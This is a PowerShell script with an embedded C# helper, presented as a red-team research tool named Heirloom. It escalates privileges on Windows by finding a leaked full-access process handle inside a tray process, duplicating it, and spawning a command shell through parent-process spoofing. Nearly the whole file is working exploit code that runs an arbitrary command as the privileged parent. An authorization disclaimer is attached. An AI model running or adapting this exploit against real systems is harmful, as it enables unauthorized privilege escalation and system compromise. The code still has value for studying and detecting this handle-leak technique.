#Requires -Version 5.1

<#
.SYNOPSIS
    Heirloom - Windows Privilege Escalation Research Tool.

.DESCRIPTION
    Demonstrates privilege escalation through inherited privileged
    process handles and parent process attribute manipulation.

    Heirloom identifies and duplicates an existing privileged process
    handle, then uses PROC_THREAD_ATTRIBUTE_PARENT_PROCESS to create
    a process under the selected parent's security context.

    This technique relies on an existing handle inheritance exposure
    and is not a universal privilege escalation method.

.PARAMETER TrayPid
    PID of the process containing the potentially leaked privileged
    process handle (e.g. TimberlineHealthTray.exe).

.PARAMETER Command
    Command line to execute.
    Defaults to cmd.exe.

.PARAMETER ParentPid
    Optional expected parent PID, currently used for logging.

.EXAMPLE
    . .\Invoke-Heirloom.ps1
    Invoke-ParentSpoof -TrayPid 1300

.EXAMPLE
    Invoke-ParentSpoof -TrayPid 1300 -Command "cmd.exe"

.EXAMPLE
    Invoke-ParentSpoof -TrayPid 1300 -Command 'cmd.exe /c whoami'

.NOTES
    Project  : Heirloom
    Author   : D4LT0N
    Platform : Windows
    Language : PowerShell 5.1+
    License  : MIT

    Intended exclusively for authorized security research,
    penetration testing, and legitimate Red Team engagements.

    Use only on systems for which explicit authorization
    has been obtained.

    Unauthorized use is prohibited.

    Use responsibly. Stay ethical.

    Copyright (c) 2026 D4LT0N.
    Licensed under the MIT License.
#>

function Invoke-ParentSpoof {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]
        [int]$TrayPid,

        [Parameter(Mandatory = $false)]
        [int]$ParentPid = 0,

        [Parameter(Mandatory = $false)]
        [string]$Command = "cmd.exe"
    )

    $code = @"
using System;
using System.Runtime.InteropServices;

public class ParentSpoofHelper
{
    public const uint PROCESS_DUP_HANDLE     = 0x0040;
    public const uint DUPLICATE_SAME_ACCESS  = 0x00000002;
    public const int  SystemExtendedHandleInformation = 64;
    public const int  PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000;
    public const uint EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
    public const uint CREATE_NEW_CONSOLE = 0x00000010;
    public const uint STATUS_INFO_LENGTH_MISMATCH = 0xC0000004;
    public const int  ObjectTypeIndex_Process = 7;

    [StructLayout(LayoutKind.Sequential)]
    public struct SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX
    {
        public IntPtr Object;
        public IntPtr UniqueProcessId;
        public IntPtr HandleValue;
        public uint   GrantedAccess;
        public ushort CreatorBackTraceIndex;
        public ushort ObjectTypeIndex;
        public uint   HandleAttributes;
        public uint   Reserved;
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO
    {
        public int cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFOEX
    {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION
    {
        public IntPtr hProcess, hThread;
        public int dwProcessId, dwThreadId;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct SECURITY_ATTRIBUTES
    {
        public int nLength;
        public IntPtr lpSecurityDescriptor;
        public int bInheritHandle;
    }

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool DuplicateHandle(IntPtr hSourceProcessHandle, IntPtr hSourceHandle,
        IntPtr hTargetProcessHandle, out IntPtr lpTargetHandle, uint dwDesiredAccess, bool bInheritHandle, uint dwOptions);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("ntdll.dll")]
    public static extern uint NtQuerySystemInformation(int SystemInformationClass, IntPtr SystemInformation,
        int SystemInformationLength, ref int ReturnLength);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool InitializeProcThreadAttributeList(IntPtr lpAttributeList, int dwAttributeCount, int dwFlags, ref IntPtr lpSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool UpdateProcThreadAttribute(IntPtr lpAttributeList, uint dwFlags, IntPtr Attribute,
        IntPtr lpValue, IntPtr cbSize, IntPtr lpPreviousValue, IntPtr lpReturnSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern void DeleteProcThreadAttributeList(IntPtr lpAttributeList);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(string lpApplicationName, string lpCommandLine,
        ref SECURITY_ATTRIBUTES lpProcessAttributes, ref SECURITY_ATTRIBUTES lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory,
        [In] ref STARTUPINFOEX lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();

    public static bool Run(int trayPid, string commandLine)
    {
        Console.WriteLine("[*] Tray PID    : " + trayPid);
        Console.WriteLine("[*] Command     : " + commandLine);

        IntPtr hTray = OpenProcess(PROCESS_DUP_HANDLE, false, trayPid);
        if (hTray == IntPtr.Zero)
        {
            Console.WriteLine("[-] OpenProcess failed: " + Marshal.GetLastWin32Error());
            return false;
        }
        Console.WriteLine("[+] Opened source process");

        IntPtr leakedHandle = FindLeakedHandle(trayPid);
        if (leakedHandle == IntPtr.Zero)
        {
            Console.WriteLine("[-] No suitable leaked Process handle found");
            CloseHandle(hTray);
            return false;
        }
        Console.WriteLine("[+] Found candidate handle: 0x" + leakedHandle.ToInt64().ToString("X"));

        IntPtr hDuplicated = IntPtr.Zero;
        bool dupOk = DuplicateHandle(hTray, leakedHandle, GetCurrentProcess(), out hDuplicated, 0, false, DUPLICATE_SAME_ACCESS);
        CloseHandle(hTray);

        if (!dupOk || hDuplicated == IntPtr.Zero)
        {
            Console.WriteLine("[-] DuplicateHandle failed: " + Marshal.GetLastWin32Error());
            return false;
        }
        Console.WriteLine("[+] Handle duplicated successfully");

        bool success = SpawnWithParent(hDuplicated, commandLine);
        CloseHandle(hDuplicated);

        return success;
    }

    private static IntPtr FindLeakedHandle(int trayPid)
    {
        int length = 0x10000;
        IntPtr buffer = IntPtr.Zero;
        int returnLength = 0;

        while (true)
        {
            buffer = Marshal.AllocHGlobal(length);
            uint status = NtQuerySystemInformation(SystemExtendedHandleInformation, buffer, length, ref returnLength);
            if (status == STATUS_INFO_LENGTH_MISMATCH)
            {
                Marshal.FreeHGlobal(buffer);
                length *= 2;
                continue;
            }
            if (status != 0)
            {
                Marshal.FreeHGlobal(buffer);
                return IntPtr.Zero;
            }
            break;
        }

        long handleCount = Marshal.ReadInt64(buffer);
        IntPtr entryPtr = buffer + 2 * IntPtr.Size;
        int entrySize = Marshal.SizeOf(typeof(SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX));

        for (long i = 0; i < handleCount; i++)
        {
            var entry = (SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX)Marshal.PtrToStructure(entryPtr, typeof(SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX));

            if (entry.UniqueProcessId.ToInt64() == trayPid &&
                entry.ObjectTypeIndex == ObjectTypeIndex_Process &&
                (entry.GrantedAccess & 0x001FFFFF) == 0x001FFFFF)
            {
                IntPtr found = entry.HandleValue;
                Marshal.FreeHGlobal(buffer);
                return found;
            }
            entryPtr += entrySize;
        }

        Marshal.FreeHGlobal(buffer);
        return IntPtr.Zero;
    }

    private static bool SpawnWithParent(IntPtr parentHandle, string commandLine)
    {
        var si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        var pi = new PROCESS_INFORMATION();
        var pattr = new SECURITY_ATTRIBUTES();
        var tattr = new SECURITY_ATTRIBUTES();
        pattr.nLength = Marshal.SizeOf(pattr);
        tattr.nLength = Marshal.SizeOf(tattr);

        IntPtr lpSize = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
        si.lpAttributeList = Marshal.AllocHGlobal(lpSize);
        InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, ref lpSize);

        IntPtr handlePtr = Marshal.AllocHGlobal(IntPtr.Size);
        Marshal.WriteIntPtr(handlePtr, parentHandle);

        UpdateProcThreadAttribute(si.lpAttributeList, 0, (IntPtr)PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            handlePtr, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero);

        bool ok = CreateProcess(null, commandLine, ref pattr, ref tattr, false,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE, IntPtr.Zero, null, ref si, out pi);

        if (ok)
        {
            Console.WriteLine("[+] Process created successfully (PID: " + pi.dwProcessId + ")");
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
        else
        {
            Console.WriteLine("[-] CreateProcess failed: " + Marshal.GetLastWin32Error());
        }

        DeleteProcThreadAttributeList(si.lpAttributeList);
        Marshal.FreeHGlobal(si.lpAttributeList);
        Marshal.FreeHGlobal(handlePtr);

        return ok;
    }
}
"@

    if (-not ("ParentSpoofHelper" -as [type])) {
        Add-Type -TypeDefinition $code -ErrorAction Stop
    }

    [ParentSpoofHelper]::Run($TrayPid, $Command)
}

# Auto-run example when script is executed directly (optional)
# Uncomment the next lines if you want it to run automatically with hardcoded values
# Invoke-ParentSpoof -TrayPid 1300 -Command "cmd.exe"
